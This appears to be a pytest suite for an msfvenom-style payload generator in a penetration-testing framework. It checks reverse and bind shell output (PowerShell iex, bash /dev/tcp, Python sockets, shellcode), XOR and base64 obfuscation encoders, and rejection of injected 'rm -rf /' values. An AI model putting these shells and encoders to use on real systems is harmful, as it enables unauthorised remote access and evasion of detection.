"""Tests for the msfvenom-style payload factory (native + encoders)."""

from __future__ import annotations

import base64
import re
from pathlib import Path

import pytest

import sentinelsx.modules.exploit.payload_gen as pg
from sentinelsx.modules.exploit.payload_gen import (
    encode_script,
    generate_payload,
    list_payloads,
)


@pytest.fixture()
def out_dir(tmp_path):
    return tmp_path / "payloads"


class TestList:
    def test_catalogue(self):
        names = {p["name"] for p in list_payloads()}
        assert "windows/powershell_reverse_tcp" in names
        assert "linux/python_reverse_tcp" in names
        assert "linux/python_bind_tcp" in names
        assert "linux/bash_reverse_tcp" in names
        assert "linux/x64/shell_reverse_tcp" in names

    def test_every_native_payload_has_format(self):
        for p in list_payloads():
            assert p["format"] in ("ps1", "py", "sh", "bin")
            assert p["description"]


class TestNativeScripts:
    def test_powershell_reverse_contains_callback(self, out_dir):
        result = generate_payload(
            "windows/powershell_reverse_tcp",
            "10.0.0.5",
            4444,
            output_file=out_dir / "sh.ps1",
        )
        assert result["backend"] == "sentinelsx-native"
        assert result["format"] == "ps1"
        body = Path(result["path"]).read_text(encoding="utf-8")
        assert "TCPClient('10.0.0.5',4444)" in body
        assert "iex $data" in body.replace("(", "(")
        assert result["size"] > 100

    def test_python_reverse_is_valid_python(self, out_dir):
        result = generate_payload(
            "linux/python_reverse_tcp",
            "10.0.0.5",
            4444,
            output_file=out_dir / "sh.py",
        )
        src = Path(result["path"]).read_text(encoding="utf-8")
        compile(src, "payload.py", "exec")  # raises on syntax error
        assert 's.connect(("10.0.0.5", 4444))' in src

    def test_python_bind_embeds_port(self, out_dir):
        result = generate_payload(
            "linux/python_bind_tcp",
            "0.0.0.0",
            5555,
            output_file=out_dir / "bind.py",
        )
        src = Path(result["path"]).read_text(encoding="utf-8")
        compile(src, "bind.py", "exec")
        assert 'server.bind(("0.0.0.0", 5555))' in src

    def test_bash_reverse(self, out_dir):
        result = generate_payload(
            "linux/bash_reverse_tcp",
            "10.0.0.5",
            4444,
            output_file=out_dir / "sh.sh",
        )
        src = Path(result["path"]).read_text(encoding="utf-8")
        assert "exec 3<>/dev/tcp/10.0.0.5/4444" in src

    def test_shellcode_bin_unchanged(self, out_dir):
        result = generate_payload(
            "linux/x64/shell_reverse_tcp",
            "127.0.0.1",
            4444,
            output_file=out_dir / "raw.bin",
        )
        raw = Path(result["path"]).read_bytes()
        assert raw == pg._linux_x64_reverse_tcp("127.0.0.1", 4444)
        assert result["format"] == "bin"

    def test_invalid_lport(self, out_dir):
        with pytest.raises(ValueError):
            generate_payload(
                "linux/python_reverse_tcp",
                "10.0.0.5",
                70000,
                output_file=out_dir / "bad.py",
            )

    def test_host_metacharacters_rejected(self, out_dir):
        with pytest.raises(ValueError):
            generate_payload(
                "linux/python_reverse_tcp",
                "127.0.0.1; rm -rf /",
                4444,
                output_file=out_dir / "bad.py",
            )

    def test_wrong_format_for_payload(self, out_dir):
        with pytest.raises(ValueError, match="not valid"):
            generate_payload(
                "linux/python_reverse_tcp",
                "10.0.0.5",
                4444,
                output_file=out_dir / "x",
                format="ps1",
            )

    def test_exe_format_points_to_msfvenom(self, out_dir):
        with pytest.raises(ValueError, match="msfvenom backend"):
            generate_payload(
                "linux/python_reverse_tcp",
                "10.0.0.5",
                4444,
                output_file=out_dir / "x",
                format="exe",
            )


class TestEncoders:
    def test_unknown_encoder(self):
        with pytest.raises(ValueError, match="unknown encoder"):
            generate_payload(
                "linux/python_reverse_tcp",
                "10.0.0.5",
                4444,
                encoder="sentinelsx/bogus",
            )

    def test_default_output_written_to_data_dir(self):
        result = generate_payload(
            "linux/python_reverse_tcp",
            "10.0.0.5",
            4555,
            encoder="sentinelsx/base64",
        )
        assert result["iterations"] == 1
        assert result["sha256"] == result["sha256"].lower()
        Path(result["path"]).unlink(missing_ok=True)  # cleanup data dir

    @pytest.mark.parametrize(
        "encoder", ["sentinelsx/base64", "sentinelsx/xor", "sentinelsx/chr"]
    )
    def test_python_encoders_compile(self, out_dir, encoder):
        for iterations in (1, 2, 3):
            result = generate_payload(
                "linux/python_reverse_tcp",
                "10.0.0.5",
                4444,
                output_file=out_dir / "enc.py",
                encoder=encoder,
                iterations=iterations,
            )
            src = Path(result["path"]).read_text(encoding="utf-8")
            compile(src, "enc.py", "exec")
            assert result["iterations"] == iterations

    def test_powershell_xor_roundtrip(self):
        """The PS1 XOR loader embeds key + blob; decoding must give the original."""
        source = pg._powershell_reverse("10.0.0.5", 4444)
        encoded = encode_script(source, "ps1", "sentinelsx/xor")
        key_match = re.search(r"\$k=@\(([\d,]+)\);", encoded)
        blob_match = re.search(r"\$b='([A-Za-z0-9+/=]+)'", encoded)
        assert key_match and blob_match
        key = [int(x) for x in key_match.group(1).split(",")]
        cipher = base64.b64decode(blob_match.group(1))
        decoded = bytes(c ^ key[i % len(key)] for i, c in enumerate(cipher))
        assert decoded.decode("utf-8") == source

    def test_powershell_chr_roundtrip(self):
        source = pg._powershell_reverse("10.0.0.5", 4444)
        encoded = encode_script(source, "ps1", "sentinelsx/chr")
        codes_match = re.search(r"\[char\[\]\]\(([\d,]+)\)", encoded)
        assert codes_match
        decoded = "".join(chr(int(c)) for c in codes_match.group(1).split(","))
        assert decoded == source

    @pytest.mark.parametrize(
        "encoder", ["sentinelsx/base64", "sentinelsx/xor", "sentinelsx/chr"]
    )
    def test_python_loader_semantics_decode_to_original(self, encoder):
        """Exec-decode the produced loader safely (loop replaced by capture)."""
        source = pg._python_reverse("10.0.0.5", 4444)
        encoded = encode_script(source, "py", encoder)
        if encoder == "sentinelsx/chr":
            decoded = "".join(
                map(
                    chr,
                    (
                        int(c)
                        for c in re.search(r"map\(chr,\[([\d,]+)\]\)", encoded)
                        .group(1)
                        .split(",")
                    ),
                )
            )
        elif encoder == "sentinelsx/base64":
            decoded = base64.b64decode(
                re.search(r'b64decode\("([A-Za-z0-9+/=]+)"\)', encoded).group(1)
            ).decode("utf-8")
        else:  # xor
            key_match = re.search(r"k=bytes\(\[([\d,]+)\]\)", encoded)
            blob_match = re.search(r'b64decode\("([A-Za-z0-9+/=]+)"\)', encoded)
            assert key_match and blob_match
            key = [int(x) for x in key_match.group(1).split(",")]
            cipher = base64.b64decode(blob_match.group(1))
            decoded = "".join(chr(c ^ key[i % len(key)]) for i, c in enumerate(cipher))
        assert decoded == source

    def test_plain_encoder_on_raw_shellcode_rejected(self):
        with pytest.raises(ValueError, match="not supported"):
            encode_script("print(1)", "bin", "sentinelsx/xor")


class TestMsfvenomBackend:
    def test_missing_binary_message(self, monkeypatch):
        import shutil

        monkeypatch.setattr(shutil, "which", lambda name: None)
        with pytest.raises(RuntimeError, match="requires msfvenom"):
            generate_payload("windows/meterpreter/reverse_tcp", "10.0.0.5", 4444)

    def test_payload_name_metacharacters(self, monkeypatch):
        with pytest.raises(ValueError, match="invalid payload name"):
            generate_payload("windows/x; rm -rf /", "10.0.0.5", 4444)
